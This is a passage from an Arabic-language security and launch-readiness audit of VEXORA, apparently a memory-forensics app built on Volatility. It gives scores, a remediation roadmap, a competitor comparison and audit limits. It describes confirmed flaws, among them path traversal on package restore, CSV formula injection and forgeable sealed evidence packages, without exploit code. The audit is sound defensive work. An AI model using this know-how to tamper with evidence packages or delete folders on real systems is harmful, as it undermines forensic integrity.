- **Path traversal:** مؤكدة في restore_package عبر case id (C-02)، ومسارات قراءة/كتابة واسعة في IPC (M-03)؛ dump يستخدم أسماء من Volatility داخل مجلد القضية.
- **CSV/HTML injection:** CSV formula injection مؤكدة بالكود (H-07)؛ HTML report يبدو محميًا بالتهريب (لم يُختبر توليده).
- **Tauri capabilities/CSP:** التحديث معطل بسبب الصلاحيات (H-08)؛ أوامر التطبيق الـ 59 غير مقيّدة بصلاحيات مخصصة؛ CSP جيد. لا shell plugin.
- **المحرك المضمّن:** manifest غير موقّع وفحص عند البدء فقط (H-10)؛ external engine غير مفحوص.
- **البيانات الخارجية:** لا يوجد أي إرسال لصورة الذاكرة أو محتواها؛ Enrichment يرسل hashes فقط إلى VirusTotal/MalwareBazaar/HashLookup بمبادرة المستخدم حسب الكود. PDF يستخدم متصفحًا محليًا، والرابط الخارجي الوحيد في Settings هو رابط ترخيص Volatility.
- **سرية الحزم:** حزمة التصدير تسرّب audit قضايا أخرى (H-02).

### 5.2 سلامة الأدلة (Evidence integrity)
- hash read-only streaming وSHA-256 tests موجودة، لكن الثقة بمدخل الواجهة وغياب كشف التغيير بنفس الحجم (H-06) والتحليل المحتمل لصورة مختلفة يبقيان فجوة.
- لا يوجد فحص hash للصورة قبل/بعد كل scan تلقائيًا؛ export_report يعيد hash ويسجل verified/changed، وهذا جيد لكنه متأخر.
- sealed غير محصّن (H-01، C-01، M-04)؛ audit chain غير مفتاحية وعالمية وقابلة لإعادة البناء (M-04)؛ تصدير audit يضم كل القضايا (H-02).
- provenance لكل تشغيل ناقص في DB/التقارير (H-09)؛ argv/engine موجود في audit.log النصي لبعض المسارات فقط.
- إعادة إنتاج التحليل محدودة: Engine pinned 2.28.2 وmanifest 1408 ملفًا وoffline mode جيدة التصور، لكن بدون تسجيل كامل لـ argv/symbols/engine hash في كل run لا يمكن الجزم بإعادة الإنتاج.
- الحزمة المستقلة فكرة ممتازة لكن تنفيذها الحالي قابل للتزوير.

### 5.3 دقة التحليل (Accuracy)
- لا توجد صورة ذاكرة في المشروع أو البيئة، لذا **لم تتم مقارنة مخرجات التطبيق مع Volatility CLI على نفس الصورة**؛ اختبار windows_info_end_to_end يتخطى دون FS_TEST_IMAGE، والاختبارات التكاملية تستخدم fake_vol.exe يعيد ثابت info.info.
- جدول parsers: core Windows المدعوم فعليًا محدود؛ most allow-listed plugins بلا typed rows (H-04).
- أسئلة Q2/Q3 تعطي clear زائف (H-03)؛ هذا أخطر خطأ دقة.
- MITRE: قواعد بها miss-mappings وخريطة الواجهة persistence-only (M-05)؛ معدل false positive غير مقيس إلا fixture واحد نظيف + corpus اصطناعي.
- التقارير تُظهر أخطاء plugin فاشلة على مستوى runs، لكن "clear" قد يظهر للمستخدم رغم أن بيانات كثيرة لم تُحلَّل.
- المعالجة الخاطئة للفشل: run فاشل يُسجَّل ok=false وstatus partial وaudit plugin.failed (جيد)، لكن نتائج قديمة تبقى (M-01)، وأسئلة/تقارير قد لا توضح حدود البيانات.

### 5.4 الاستقرار والأداء (Stability & Performance)
- لم نختبر 8/16/32GB ولا RAM/CPU أو تجميد UI فعليًا. من الكود: أكبر المخاطر هي stderr غير المحدود، raw stdout غير المحدود على القرص، عدم timeout في probe/verbose_help/YARA file scan، مشاكل الإلغاء/التشغيل المتوازي (H-05)، وقراءة dump لكل الملفات في الذاكرة/المسح (20k rows ثم 2000 معروضة).
- توجد تدابير جيدة: streaming hash بـ4MiB، progress events مخففة 100ms، MAX_ROWS 100k، حد 512MiB لحجم ملف dump، timeout قابل للتهيئة، parallel/serial flag.
- لا توجد اختبارات أداء آلية أو قياسات CI على ذاكرة كبيرة؛ README يذكر قياسات YARA (1,311 matches/33s و15,694/4m5s) لكن لم نتمكن من تأكيدها دون صورة.
- المسارات العربية/المسافات: تمرير argv منفصل وCommand::new يدعم عادة المسافات/Unicode، لكن لا اختبارات ولا تجربة حقيقية؛ mark unverified.

### 5.5 تجربة المستخدم (UX)
- واجهة غنية ومنظمة بصفحات واضحة (Intake → Analysis → Plugins → Reports) وتصميم حديث حسب README screenshots (لم نفتحها بصريًا).
- RTL/LTR: تبديل ديناميكي عبر document.dir/lang وإيزولاية bidi جيدة، لكن CSS به left/right ثابتة ونصوص إنجليزية صلبة (M-08)؛ يحتاج جولة بصرية عربية/إنجليزية.
- رسائل الخطأ: يوجد عرض لأخطاء التشغيل في runs، لكن تحديث التطبيق يفشل بصمت (H-08)، و"clear" الكاذب (H-03) أسوأ من الخطأ.
- سهولة الاستخدام: وجود scan profiles مبسط جيد، لكن تعريف Malware/Full يشغّل plugins غير مفيدة حاليًا؛ يحتاج تبسيط/صدق في التسميات.
- إمكانية الوصول/لوحة المفاتيح/الاختصارات لم تُختبر.

### 5.6 التوزيع والترخيص (Distribution & License)
- **المثبتات:** إعدادات NSIS (per-user، لغات عربية/إنجليزية) وMSI وportable script موجودة؛ لم نبنِ مثبتًا أثناء التدقيق (الـ target/release المحلي يحتوي على ما يبدو أنه حتى 2.1.0 ولا يوجد أثر 2.1.1). docs/LAUNCH.md (بتاريخ 2026-12-11) يعلن أن installer-smoke وmsi-smoke وmanifest/sig لـ 2.1.1 تمت، لكنه يقر بأن **التوقيع Authenticode غير متاح لغياب الشهادة، وSmartScreen على VM نظيف غير مختبر، وتجربة التحديث 2.1.1→2.1.2 غير منفذة**.
- **التوقيع/الثقة:** لا شهادة Authenticode؛ سيكون هناك تحذير SmartScreen عند التثبيت على أجهزة العملاء؛ التحديث الموقّع بـ minisign للملفات قائم التصور لكن التحديث التلقائي معطل (H-08) ولم يُختبر end-to-end. ثقة المستخدم في أداة DFIR تتطلب توقيع كود وهوية ناشر.
- **جهاز نظيف:** لم يُتحقق من التثبيت دون WebView2/Rust/Node ولا من إلغاء التثبيت الذي يحفظ القضايا على VM فعلي.
- **الترخيص:** LICENSE للمشروع هو **Volatility Software License 1.0 (VSL)** وليس MIT/Apache. المحرك المضمّن Volatility 3.2.28.2 بنفس الترخيص، مع THIRD-PARTY-NOTICES وVOLATILITY-LICENSE. الالتزام بمتطلبات VSL (نشر المصدر/الإشعارات) يحتاج مراجعة قانونية، و**الإصدار التجاري مغلق المصدر قد يتعارض مع VSL** ما لم يوجد إذن/ترخيص منفصل من Volatility Foundation. قبل الإطلاق يجب التأكد من أن توزيع الحزمة/المثبت يستوفي VSL (بما في ذلك ذكر التعديلات إن وجدت).
- **License compliance للمكونات الأخرى:** CPython (PSF)، pip (MIT)، capstone BSD-3، pefile MIT، pycryptodome، yara-x BSD-3، crates Rust — الإشعارات موجودة في legal/THIRD-PARTY-NOTICES.md لكن يُنصح بمراجعة آلية SBOM قبل كل إصدار.
- **آلية الإطلاق:** docs/LAUNCH.md يحدد شروط الاكتمال: مثبت موقّع بلا SmartScreen، تحديث وإعادة تشغيل حقيقي، تحقق طرف ثالث على جهاز آخر، مثبت/مزيل يحفظ الأدلة، صفحة تنزيل وhashes صحيحة. هذه الشروط غير مستوفاة الآن.

---

## 6. الدرجات (من 10) والحكم

| المحور | الدرجة | السبب المختصر |
|---|---|---|
| Architecture | 6.5 | فصل واضح بين React/Tauri/Rust/SQLite/Engine/Verifier وفكرة package مستقلة ممتازة؛ لكن أوامر IPC واسعة وعالمية، ScanControl وaudit chain عالميان، وحدود الثقة بين WebView والملفات غير كافية |
| Code quality | 6.0 | clippy نظيف، 172 اختبارًا ناجحًا، أسماء/تقسيم معقول للملفات؛ لكن ملفات ضخمة (case.rs ~103KB، db.rs ~116KB، report.rs ~132KB، seal.rs ~54KB)، fmt يفشل، 9 lint warnings، تكرار/مسارات منفصلة للتسجيل |
| Security | 3.0 | C-01/C-02 حرجتان ومثبتتان؛ H-01/H-02/H-05/H-07/H-10؛ CSV injection وصلاحيات IPC واسعة؛ نقاط إيجابية: لا shell، allow-list، CSP، React escaping، read-only، DPAPI، إرسال hashes فقط |
| Evidence integrity | 4.0 | hash streaming وread-only وaudit/seal موجودة تصوريًا، لكن الثقة بمدخل العميل، فحص الحجم فقط، الختم غير المكتمل، القضية المختومة قابلة للتعديل، سجل runs ناقص، audit قابل لإعادة البناء |
| Analysis accuracy | 4.0 | core parsers واختبارات موجودة، لكن most allow-listed plugins بلا parsing، Q2/Q3 clear زائف، MITRE ناقص/خاطئ أحيانًا، لا تحقق على صورة حقيقية ولا قياس false positives كافٍ |
| Performance | 4.0 | streaming hash وحدود صفوف وtimeouts جيدة نظريًا؛ stderr/raw بلا حدود، إلغاء هش، لا اختبارات 8/16/32GB، YARA/help بلا timeout |
| UI | 5.5 | تصميم غني وتنظيم جيد ودعم RTL ديناميكي؛ نصوص إنجليزية صلبة، CSS غير منطقي كاملًا، حالات فشل صامتة، ملفات تعريف مبالغة في التغطية |
| Tests | 4.0 | 172 اختبارًا وclippy ناجح، لكن لا اختبار هجمات للحزم/restore، لا اختبار صورة حقيقية في CI افتراضيًا، foreground tests بسيطة، fake engine، fmt أحمر، أرقام README غير دقيقة |
| Documentation | 4.0 | README غني مع إشعارات ترخيص وLAUNCH.md صريح في المخاطر؛ لكنه يبالغ في أرقام/ضمانات غير واقعية (H-09، H-10، M-06، L-03) |
| Launch readiness | 2.0 | لا توقيع Authenticode، لا تحديث فعلي، لا VM نظيف/تجربة تحديث/تسليم حقيقي، CI أحمر، ثغرات حرجة مفتوحة، ولا تحقق على صورة ذاكرة حقيقية |

**التقييم الإجمالي المرجّح: 3.8 / 10** (ليس متوسطًا حسابيًا؛ وزن أعلى للأمن/سلامة الأدلة/جاهزية الإطلاق).

**الحكم النهائي:** **غير جاهز للإطلاق (Not Ready).**  
- **ليس جاهزًا حتى لـ Release Candidate رسمي.**  
- **مسموح فقط**: تجارب داخلية/مختبرية على بيانات غير حساسة، وبعد إصلاح C-01 وC-02 فورًا (لأن استيراد حزمة خبيثة قد يحذف مجلدات).  
- **غير مسموح**: استخدام على قضايا حقيقية، تسليم تقارير/حزم لعملاء أو محاكم، أو نشر عام قبل إغلاق كل Critical وHigh على الأقل واستيفاء شروط docs/LAUNCH.md.

---

## 7. مقارنة مع الأدوات المنافسة (معلومات عامة من الويب — ليست تجربة يدوية)

**مصادر عامة تم الاطلاع عليها أثناء التدقيق:** صفحة MemProcFS على GitHub (github.com/ufrisk/MemProcFS) ونتائج وصف MemProcFS-Analyzer؛ ونتائج وصف PassMark Volatility Workbench (منها صفحة Softpedia وGitHub winget issue وOSForensics tutorial). لم نُجرِ تثبيتًا أو قياسًا فعليًا لأي منها.

| الأداة | نموذجها وقوتها | نقاط ضعفها/اختلافها عن VEXORA | مقارنة مع VEXORA الحالي |
|---|---|---|---|
| **MemProcFS** (Ulf Frisk) | مفتوحة المصدر، تعرض الذاكرة الفيزيائية كـ virtual file system، وحدات تحليل، acquisition حي عبر leech-agent/PMEM، API قوي، مجتمع وموديلات واسعة، Windows-centric | ليست واجهة قضايا/تقارير جاهزة للمحكمة؛ تعتمد على CLI/filesystem/API وتحتاج خبرة؛ لا نعلم تفاصيل الترخيص هنا | VEXORA أسهل للمستخدم النهائي عربيًا ولديه workflow وتقارير، لكن MemProcFS أنضج تقنيًا وأكثر ثباتًا في قراءة البنية/المكونات الحيوية؛ VEXORA يحتاج إثبات دقة على صور حقيقية قبل المقارنة |
| **PassMark Volatility Workbench** | GUI مجاني/بسيط يغلّف Volatility لتشغيل plugins على Windows؛ سهل التعلم | حسب المصادر المتاحة: واجهة تشغيل بسيطة، لا سلسلة حيازة/تقرير/تحقق حزم متكامل، اعتماد على إصدارات Volatility التقليدية؛ PassMark تقدم أيضًا OSForensics كمنصة أوسع | VEXORA يطمح لمنتج متكامل (intake → analyze → report → sealed package) وليس مجرد GUI؛ لكن Workbench أبسط وبلا ادعاءات "sealed" غير محققة؛ VEXORA حاليًا أقل أمانًا بسبب C-01/C-02 |
| **الحلول التجارية الشاملة** (Magnet AXIOM Cyber، Belkasoft X، OSForensics، Cyber Triage — معرفة عامة) | acquisition + analysis + case management + reporting + دعم/شهادات/تدريب؛ نضج مؤسسي وقبول قضائي أوسع | أغلى بكثير، أقل شفافية كود، ليست متخصصة بنفس قدر Volatility 3 أو عربية-first | VEXORA يستهدف شريحة "local-first، offline، عربي، شفاف"؛ لكنه لا يملك بعد نضجها في الاختبار الحقيقي، التوقيع، الدعم، والامتثال القانوني |

**الخلاصة التنافسية:** لا يستطيع VEXORA منافسة MemProcFS في العمق/النضج ولا الحلول التجارية في الثقة المؤسسية اليوم. ميزته القابلة للدفاع هي **workflow عربي محلي مع حزمة تحقق مستقلة وخصوصية offline**، لكن هذه الميزة نفسها هي الأكثر تضررًا من C-01/C-02/H-02، لذا إصلاحها شرط وجود لا تحسين.

---

## 8. خارطة الطريق بخمس مراحل

**الرموز:** P0 = حاجز إطلاق، P1 = مهم للإطلاق، P2 = لاحق. الجهد: S (أيام)، M (أسبوع–أسبوعان)، L (3–6 أسابيع أو أكثر). كل بند له معيار قبول قابل للاختبار.

### المرحلة 1: إصلاحات الأمن والـ Critical
| المهمة | الأولوية | الجهد | الاعتماد | معيار القبول | إطلاق؟ |
|---|---|---|---|---|---|
| Seal v2 + المتحقق v2 (تغطية كل الحقول + إلزام التوقيع) | P0 | L | قرار schema v2 | حزمة معدّلة بأي حقل أو بلا توقيع تفشل؛ اختبار انحدار لـ sealed-tampered.zip يفشل | Must |
| إصلاح restore traversal وتوليد case id جديد آمن | P0 | S/M | لا | حزم traversal.zip وغيرها تفشل؛ canonical path داخل cases؛ لا remove_dir_all عشوائي | Must |
| فرض sealed مركزيًا (dump_files, audit_note, كل مسارات الكتابة) | P0 | M | لا | كل محاولة كتابة/تفريغ/audit على قضية مختومة تفشل ولا تغيّر DB/audit | Must |
| عزل audit لكل قضية ومنع تصدير صفوف قضايا أخرى | P0 | M | Seal v2 | اختبار قضيتين: audit.json لقضية لا يحتوي أي أثر للأخرى | Must |
| إصلاح Q2/Q3 وallow-list/scan profiles (تحليل أو إزالة + unknown بدل clear) | P0 | M | لا | psxview/ldrmodules ناقصة التحليل لا تعطي clear؛ الـ plugins المعروضة كلها تُحلَّل أو موسومة raw only | Must |
| تصحيح CSV formula injection في المصدرات الثلاثة | P0 | S | لا | اختبارات قيم تبدأ = + - @ tab/CR لا تتحول لصيغة | Must |
| تحديد سلوك التحديث: صلاحيات + إذن المستخدم + إزالة الفحص الصامت/إظهار الخطأ | P0 | S/M | لا | فحص تحديث يدوي ناجح من 2.1.1 إلى 2.1.2 على VM؛ لا اتصال شبكي دون موافقة | Must |
| تقييد أوامر IPC الحساسة (read_text_file/CSV export) للمسارات المسموحة | P0 | M | لا | محاولات قراءة/كتابة خارج مجلد القضية/المسار المصرح تفشل | Must |
| اختبارات انحدار للهجمات (C-01، C-02، H-01، H-07) | P0 | S | البنود أعلاه | الاختبارات موجودة في CI وتفشل عند إعادة إدخال الثغرة | Must |

### المرحلة 2: الاستقرار وسلامة الأدلة والاختبارات
| المهمة | الأولوية | الجهد | الاعتماد | معيار القبول | إطلاق؟ |
|---|---|---|---|---|---|
| إصلاح ScanControl (لكل scan) + إلغاء فوري + إعادة محاولة kill + حد stderr/raw | P0 | M | لا | اختبارات إلغاء قبل/أثناء التنفيذ لا تترك python/vol؛ timeout يقتل العملية دائمًا | Must |
| سلامة hash: إعادة حساب في create_case + كشف تغير المحتوى + تحقق قبل/بعد | P0 | M | لا | مدخل sha مزيف مرفوض؛ تغيير بنفس الحجم يُكتشف/يُحذّر | Must |
| Provenance schema v12 (argv/engine path+hash/symbols/version لكل run) في DB والتقارير والحزمة | P0 | M | Seal v2 | تشغيل dump/YARA/scan/info يعرض كل الحقول في JSON/تقرير وحزمة | Must |
| manifest موقّع + إعادة تحقق/ربط hash كامل للمحرك | P1 | L | توقيع الإصدار | تعديل engine+manifest يُرفض؛ اختبار تغيير ملف بعد البدء | Must قبل الادعاء |
| نظافة إعادة الفحص/التفريغ (لا نتائج قديمة، dump_dir لكل تشغيل) | P1 | M | schema v12 | فشل إعادة تشغيل plugin لا يعرض نتائج سابقة على أنها حالية؛ ملفات dump لا تختلط | Must |
| إصلاح fmt + lint + cargo audit/تحديث المعتمديات | P0 | S | لا | CI أخضر بلا fmt/lint؛ cargo audit مع سياسة موثقة | Must |
| اختبارات صور حقيقية: Win10/11 (8/16/32GB) ومقارنة مع Volatility CLI عبر plugins | P0 | L | صورة اختبار مرخصة | تقرير فرق يوضح التطابق ≥ العتبة المتفق عليها؛ CI ليلية/يدوية على image fixture | Must |
| اختبارات مسارات عربية/مسافات، إلغاء، توازي، وفشل XML/JSON، fuzzing للمدخلات | P1 | M | لا | كل الحالات تمر بلا crash/تعليق وسلوكها موثق | Must (baseline) |
| إظهار أخطاء/حدود البيانات بوضوح (failed/unparsed/truncated) في UI والتقارير | P1 | M | H-03/H-04 | أي بيانات ناقصة تظهر كتحذير في القضية والتقرير | Must |

### المرحلة 3: واجهة المستخدم وتجربة المستخدم
| المهمة | الأولوية | الجهد | الاعتماد | معيار القبول | إطلاق؟ |
|---|---|---|---|---|---|
| إكمال i18n (إزالة كل النصوص الإنجليزية الصلبة) ومراجعة RTL/LTR بصريًا | P1 | M | لا | لا نصوص صلبة في صفحات رئيسية؛ لقطات ar/en معتمدة؛ lint يمنع النصوص الحرفية | Must |
| تبسيط/صدق scan profiles ووسم plugins غير المحللة | P0 | S | H-04 | كل profile لا يضم plugin غير مفيد؛ أو يوضح "raw only" | Must |
| تحسين حالات الفشل/الفراغ: تمييز "لم يُحلَّل" عن "لا يوجد" | P0 | M | H-03 | سيناريو plugin فاشل/فارغ يظهر بوضوح ولا يظهر clean | Must |
| MITRE UI: تضمين كل findings أو توضيح النطاق + تنويه مراجعة | P2 | S/M | M-05 | الخريطة تعكس كل findings المصنفة أو تسمي "persistence only" بوضوح | مؤجل جزئيًا |
| تحسين onboarding/نموذج قضية تجريبية ورسائل الإعداد | P1 | S/M | لا | مستخدم جديد يكمل قضية تجريبية دون مساعدة | Must خفيف |
| إمكانية الوصول، اختصارات، وتناسق ألوان/تباين | P2 | M | لا | فحص لوحة مفاتيح/تباين أساسي | Deferrable |

### المرحلة 4: ميزات إطلاق مهمة (بعضها مؤجل)
| المهمة | الأولوية | الجهد | الاعتماد | معيار القبول | إطلاق؟ |
|---|---|---|---|---|---|
| تقوية YARA (temp آمن، timeout، سلامة المحرك، تقدم/إلغاء) | P1 | M | المرحلة 1/2 | لا تعليق؛ temp محمي؛ لا يتجاوز engine gate | Must |
| إعادة اختبار EVTX/Compare/Archive/Restore E2E وتوثيق Arabic paths | P1 | M | لا | اختبارات E2E مع ملفات فعلية تعمل على جهاز نظيف | Must خفيف |
| اختبار وتثبيت PDF (fallback واضح عند غياب Edge/Chrome) واختبار STIX/MISP/DOCX | P1 | M | لا | توليد ناجح/خطأ واضح مع توثيق المتطلبات | Must |
| محرك قواعد MITRE مُصحح + قياس false-positive على محفظة real benign/malicious | P1 | M/L | M-05 | تقرير قياس ومعدل FP مقبول ومراجعة خبير | P1 (يمكن تأجيله لما بعد beta؟) |
| Portable build وMSI/NSIS smoke على VMs نظيفة | P1 | M | المرحلة 5 توقيع | تثبيت/تشغيل/إلغاء ناجح مع حفظ القضايا | Must |
| توسعة parsers (psscan/svcscan/handles/scheduled_tasks…) | P2 | L | H-04 | كل parser له fixtures واختبارات | Deferrable بعد الإطلاق |
| Plugin SDK/توسيع Linux/macOS | P2 | L | قرار منتج | نموذج أولي موثق | Deferrable |

### المرحلة 5: التغليف والتوثيق والبيتا والإطلاق
| المهمة | الأولوية | الجهد | الاعتماد | معيار القبول | إطلاق؟ |
|---|---|---|---|---|---|
| شراء/توفير شهادة Authenticode وتوقيع المثبتات والتحقق من SmartScreen على VM نظيف | P0 | M | المرحلة 1–4 | تثبيت بلا تحذير SmartScreen على VM نظيف/سمعة مناسبة | Must |
| تجربة تحديث حقيقية 2.1.1→2.1.2 (أو الإصدار التالي) + إعادة تشغيل + rollback | P0 | M | H-08 + توقيع | التحديث ينجح من إصدار قديم موقّع، مع إشعار/موافقة واختبار فشل آمن | Must |
| اختبار التثبيت/إلغاء التثبيت وحفظ القضايا على VM نظيف بلا WebView2/Rust/Node | P0 | M | مثبتات | قضية تُنشأ، تغلق، يعاد فتح التطبيق، تبقى البيانات؛ إلغاء التثبيت لا يحذف القضايا | Must |
| تحديث README/الموقع/النداءات التسويقية لتطابق الكود + مراجعة VSL قانونية + SBOM/إشعارات | P0 | S/M | المرحلة 1–2 | لا ادعاء غير مثبت؛ موافقة قانونية على الترخيص؛ SBOM مرفق | Must |
| بيتا مغلقة 5–10 مستخدمين DFIR وبيانات غير حساسة + تحقق طرف ثالث على جهاز آخر | P0 | M | كل ما سبق | قائمة أعطال مغلقة؛ تحقق حزمة من طرف خارجي مستقل ناجح؛ قرار Go/No-Go | Must |
| صفحة تنزيل + hashes + قناة دعم/إبلاغ ثغرات + نشر v3.0.0 | P0 | S/M | البيتا | artifacts منشورة ومطابقة للـ hashes؛ دليل مستخدم؛ إعلان الإطلاق | Must |
| مزايا إضافية (plugin SDK، مساعد AI محلي، مقارنة متقدمة) | P2 | L | ما بعد الإطلاق | — | Deferrable |

---

## 9. التوسع المستقبلي (3 / 6 / 12 شهرًا) وتقييم الميزات

### 9.1 تقييم الميزات
| الميزة | الفائدة | المستخدم المستهدف | الصعوبة | مخاطر رئيسية | التوصية |
|---|---|---|---|---|---|
| **YARA + Sigma** | YARA موجود جزئيًا للذاكرة/الملفات؛ Sigma يضيف كشف سلوكي من EVTX/الأحداث؛ قيمة تحليلية عالية | محللو DFIR/SOC، CTF، تحقيقات الحوادث | YARA: S/M، Sigma: M/L | Sigma يحتاج مصادر أحداث/winlog/قواعد كبيرة، false positives، أداء، توافق ترخيص القواعد | تفعيل YARA المُحصّن أولًا (3 أشهر)، Sigma كنموذج أولي (6 أشهر) |
| **Timeline موحّد** | دمج أحداث process/network/EVTX/file في خط زمني واحد يكشف التكتيكات والترتيب | محلل حوادث، فرق استجابة | M | تطبيع الطوابع الزمنية وtimezones، PID reuse، ضجيج/أحداث مفقودة، أداء | مهم (3–6 أشهر) بشرط ربط كل حدث بمصدره وثقة زمنية |
| **مقارنة صور/قضايا (Image comparison)** | يكشف ما تغيّر بين ذاكرتين (عمليات/اتصالات/رموز) ويقارن قبل/بعد الاختراق | مختبرو برمجيات خبيثة، تحقيقات متعددة النقاط، IR | M/L | تطبيع المعرّفات، اختلاف الإصدارات/البنية، false differences، خصوصية | ميزة تمييزية جيدة (6 أشهر) بعد إصلاح مقارنة القضايا الحالية |
| **صور Linux/macOS** | توسيع السوق خارج Windows ودعم مختبرات/سحابة | DFIR متعدد الأنظمة، شركات، مختبرات | L | parsers/رموز/توافق توزيعات، QA، ملفات ضخمة، التزامات ترخيص | 6–12 شهرًا تدريجيًا (ابدأ Linux) |
| **نظام Plugins/SDK** | مجتمع يضيف محللات/قواعد/تصدير؛ مواكبة Volatility بسرعة | مطورون، فرق DFIR متقدمة، مزودو خدمات | L | أمان تشغيل كود غير موثوق، sandbox، صيانة API، جودة، مسؤولية قانونية | 6–12 شهرًا بعد Seal v2 ونموذج صلاحيات واضح |
| **إدارة القضايا المتقدمة** | تصنيف/وسوم/مهام/بحث عبر قضايا، أرشفة وتقارير متعددة | مكاتب DFIR، فرق law enforcement، مستشارون | M | تعقيد UX، أداء DB، خصوصية، تنظيم الأدلة | 3–6 أشهر (تحسينات فوق الموجود) |
| **التعاون (Collaboration)** | محللون يعملون على قضية واحدة، مراجعة نظيرة، سجل تغييرات | فرق DFIR متوسطة/كبيرة، مؤسسات | L | يتطلب خادم/مزامنة/هوية/تشفير وإدارة صلاحيات؛ يهدد "local-only"؛ يزيد سطح الهجوم | 12 شهرًا+ بنسخة Enterprise اختيارية (self-hosted) |
| **مساعد AI محلي يستشهد بالأدلة** | تلخيص/اقتراح فرضيات/ترتيب خطوات مع مراجع قابلة للنقر؛ يرفع الإنتاجية | محللون مبتدئون/متوسطون، فرق كبيرة | M/L | هلوسة، تسريب بيانات إن استخدم سحابة، تكلفة أجهزة، حاجة إلى grounding صارم وتوثيق حدود المسؤولية | 6–12 شهرًا، محلي 100% افتراضيًا مع اقتباس artifact IDs فقط |
| **نسخة تجارية** | إيراد لتمويل التطوير والدعم/الشهادات | مؤسسات، حكومات، شركات استشارية | M (قانوني/تجاري) وليس تقني بحت | **مخاطر ترخيص VSL** (إلزام نشر المصدر/المشتقات)، علامة تجارية، دعم، التزامات | لا تبدأ قبل مراجعة قانونية لـ VSL؛ نموذج self-hosted/دعم/تدريب قد يكون أنسب |

### 9.2 خطة 3/6/12 شهرًا
- **0–3 أشهر (تثبيت الأساس):** إنجاز المراحل 1–2 بالكامل (Seal v2، restore آمن، sealed guard، provenance v12، scan/cancel/hash integrity، إصلاح CI والأداء الأساسي) + بيتا مغلقة + اختبارات صور حقيقية + YARA hardening + إكمال i18n. الهدف: منتج يمكن الوثوق به على قضية حقيقية ولو بنطاق Windows core.
- **3–6 أشهر (تعميق التحليل):** timeline موحّد، مقارنة قضايا/صور، توسعة parsers (psscan/svcscan/handles/scheduled_tasks)، Sigma prototype، تقارير أغنى، وقياس FP/MITRE على محفظة واسعة، وتحسينات إدارة القضايا، وبدء نموذج Plugin SDK. الهدف: قيمة تحليلية تتجاوز "مشغل Volatility".
- **6–12 شهرًا (توسيع المنصة):** Linux ثم macOS تدريجيًا، SDK/plugins موثوق، مساعد AI محلي مع citations وسياسة خصوصية صارمة، تعاون self-hosted اختياري، ودراسة نسخة تجارية بعد تسوية VSL. الهدف: منصة DFIR محلية قابلة للتوسع ومؤسسية.

### 9.3 أفضل 5 عوامل تمييز (مرتبة)
1. **سلسلة حيازة قابلة للتحقق خارجيًا (Seal v2 + vexora-verify مستقل، offline):** إذا أُصلحت، تصبح الميزة الأقوى: حزمة قضية يستطيع طرف ثالث فحصها دون قاعدة بيانات أو شبكة، مع تغطية كاملة للحقول والتقارير والصورة. لا منافس مباشر مجاني معروف يجمع هذا معًا.
2. **workflow عربي-first محلي وآمن:** واجهة RTL كاملة + تقارير عربية + offline + إعداد سهل لفرق DFIR في المنطقة؛ منافسة أقل بكثير من الأدوات الإنجليزية.
3. **مساعد AI محلي يستشهد بالأدلة (لاحقًا):** قيمة عالية للمحللين، لكن فقط إن بقي محليًا/اختياريًا، مع كل استنتاج مرتبط بـ artifact ID ومراجعة بشرية؛ لا يُبنى قبل وجود بيانات موثوقة وSeal صحيح.
4. **مقارنة الصور/الخط الزمني الموحّد:** كشف التغيرات بين صور/قضايا وتجميع الأحداث في timeline قابل للتصفية والتصدير؛ يفيد IR/ malware labs ويميز عن Volatility Workbench.
5. **قابلية التوسع عبر Plugins + حزم قواعد (YARA/Sigma) مع توقيع وسياسة أمان:** يجعل المنتج نظامًا بيئيًا لا أداة ثابتة، لكن قيمته مشروطة بوجود sandbox/permissions وSeal موثوق.

---

## 10. ما لم يُتحقق منه (حدود التدقيق)

1. **لا توجد صورة ذاكرة حقيقية** في المشروع أو بيئة التدقيق؛ لذلك لم نتمكن من:
   - مقارنة مخرجات VEXORA مع Volatility 3 CLI على نفس الصورة.
   - قياس وقت/RAM على صور 8GB و16GB و32GB أو مراقبة تعليق الواجهة/الأداء/الـ orphan processes فعليًا.
   - التحقق من دقة parses على بيانات Windows حقيقية (خاصة psxview/ldrmodules/malfind/netscan) أو false-positive rate.
   - اختبار تنزيل الرموز ثم scan offline، ولا سلوك مسارات عربية/بمسافات في المحرك الحقيقي.
2. **لم يُشغَّل التطبيق بواجهته الرسومية** أثناء التدقيق؛ لم نختبر RTL/LTR بصريًا، ولا رسائل الأخطاء، ولا تجميد UI، ولا تدفق الشاشات، ولا PDF عبر Edge/Chrome، ولا EVTX/compare/archive/restore واجهيًا.
3. **لم يُنفَّذ restore_package الخبيث فعليًا** بسبب فشل binary اختبار خارجي بـ 0xc0000139 (STATUS_ENTRYPOINT_NOT_FOUND)؛ الثابت بالتنفيذ هو قبول vexora-verify للحزمة traversal.zip (ok:true exit 0) ونجاح تزوير sealed-tampered.zip. الحذف/الكتابة عبر restore مستنتجان من الكود (seal.rs:994-1016).
4. **لم يُبنَ مثبت NSIS/MSI جديد أثناء التدقيق** ولم نختبر التثبيت/إلغاء التثبيت/التحديث/التوقيع/SmartScreen على VM نظيف؛ اعتمدنا فقط على إعدادات المستودع وما يذكره docs/LAUNCH.md (الذي يقر بأن التوقيع والتحديث وSmartScreen غير مكتملة).
5. **لم تُجرَ مراجعة قانونية متخصصة لترخيص VSL**؛ ما ورد هو تحليل مخاطر من نص الترخيص وREADME ويحتاج محاميًا/مراجعة Volatility Foundation قبل الإطلاق التجاري.
6. **معلومات المنافسين** من وصف عام على الويب (MemProcFS GitHub، PassMark Volatility Workbench listings) وليست تجربة يدوية ولا مقارنة أداء.
7. **مراجعة الأمان ليست اختبار اختراق كاملًا**؛ لم نفحص كل سطر في كل ملف، ولا أمان WebView/Chromium الأساسي، ولا أمن سلسلة التوريد الخاصة بـ npm/cargo بما يتجاوز npm audit/cargo audit المتاحين وقت التدقيق.
8. **لم تُختبر الشبكة/الـ updater/الـ enrichment** فعليًا، ولم نتأكد إن كان اتصال GitHub سيُرفض قبل الشبكة أم بعدها؛ الاستنتاج مبني على غياب الصلاحيات في capabilities ووجودها في schema.
9. **بوابة CI الكاملة** لم تُشغَّل عبر GitHub Actions؛ نفذنا الأوامر محليًا (fmt/clippy/test/build/audit/lint). النتائج المحلية تظهر فشل fmt و9 تحذيرات lint.
10. **ما لم يُذكر صراحة كـ [مؤكد بالتنفيذ] هو [مستنتج من الكود] أو [يحتاج تحقق]** وفق الوسوم أعلاه، ويجب إعادة اختباره في بيئة تشغيل حقيقية قبل الاعتماد النهائي على أي حكم.

---

## 11. الخلاصة النهائية

